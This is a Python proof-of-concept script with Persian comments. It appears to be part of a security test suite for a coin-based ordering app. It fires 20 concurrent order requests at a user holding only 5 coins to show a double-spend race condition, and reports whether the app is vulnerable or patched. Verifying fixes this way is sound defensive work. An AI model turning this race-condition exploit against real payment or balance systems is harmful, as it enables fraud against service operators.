"""
PoC #3 — Race Condition در کسر سکه (Double-Spend)
==================================================
باگ: CoinService.spend_coins ابتدا `user.coins < amount` را چک می‌کند و سپس جداگانه
     `user.coins -= amount` می‌کند؛ بدون atomic update یا lock.
نتیجه: چند درخواست هم‌زمان می‌توانند هم‌زمان از موجودیِ یکسان عبور کنند و
       بیش از موجودی خرج شود (موجودی منفی / سکه‌ی مفت).

سناریو:
  کاربر فقط ۵ سکه دارد. هزینه‌ی هر سفارش ۵ سکه است.
  ۲۰ درخواستِ هم‌زمانِ ساخت سفارش می‌فرستیم.
  - امن: فقط ۱ سفارش موفق می‌شود و موجودی ۰.
  - آسیب‌پذیر: چند سفارش موفق می‌شود و موجودی منفی می‌شود.

امید: نسخه‌ی قدیمی -> VULNERABLE ، نسخه‌ی پچ‌شده -> SECURE
"""
from config import BASE_URL, USER, ADMIN, login, get_csrf
import threading

SUCCESS = []
LOCK = threading.Lock()


def create_order(session, token):
    r = session.post(f"{BASE_URL}/orders/new", data={
        "csrf_token": token,
        "platform": "bale",
        "target_link": "@racetestgroup",
        "target_title": "race",
        "target_description": "",
        "total_members": "1",          # هزینه = 1 * 5 = 5 سکه
    }, allow_redirects=True)
    if "ایجاد شد" in r.text:
        with LOCK:
            SUCCESS.append(1)


def topup_user():
    """ادمین ۵ سکه به کاربر تست می‌دهد."""
    admin = login(ADMIN)
    # پیدا کردن id کاربر
    users_page = admin.get(f"{BASE_URL}/admin/users").text
    import re
    m = re.search(r"/admin/users/(\d+)/coins", users_page)
    if not m:
        print("  [!] کاربر تست پیدا نشد؛ اول آن را ثبت‌نام کنید.")
        return False
    uid = m.group(1)
    token = get_csrf(admin.get(f"{BASE_URL}/admin/users/{uid}/coins").text)
    admin.post(f"{BASE_URL}/admin/users/{uid}/coins", data={
        "csrf_token": token, "action": "add", "amount": "5",
    })
    return True


def main():
    print("  → شارژ ۵ سکه برای کاربر تست توسط ادمین...")
    if not topup_user():
        return

    s = login(USER)
    token = get_csrf(s.get(f"{BASE_URL}/orders/new").text)

    print("  → ارسال ۲۰ درخواست هم‌زمان ساخت سفارش (هرکدام ۵ سکه)...")
    threads = [threading.Thread(target=create_order, args=(s, token)) for _ in range(20)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    ok = len(SUCCESS)
    balance = s.get(f"{BASE_URL}/api/me").json().get("coins")
    print(f"  → سفارشات موفق: {ok} | موجودی نهایی: {balance}")

    if ok > 1 or (balance is not None and balance < 0):
        print("[VULNERABLE] با ۵ سکه، بیش از یک سفارش ۵ سکه‌ای موفق شد = Double-Spend.")
    else:
        print("[SECURE] فقط یک سفارش موفق شد و موجودی منفی نشد.")


if __name__ == "__main__":
    main()
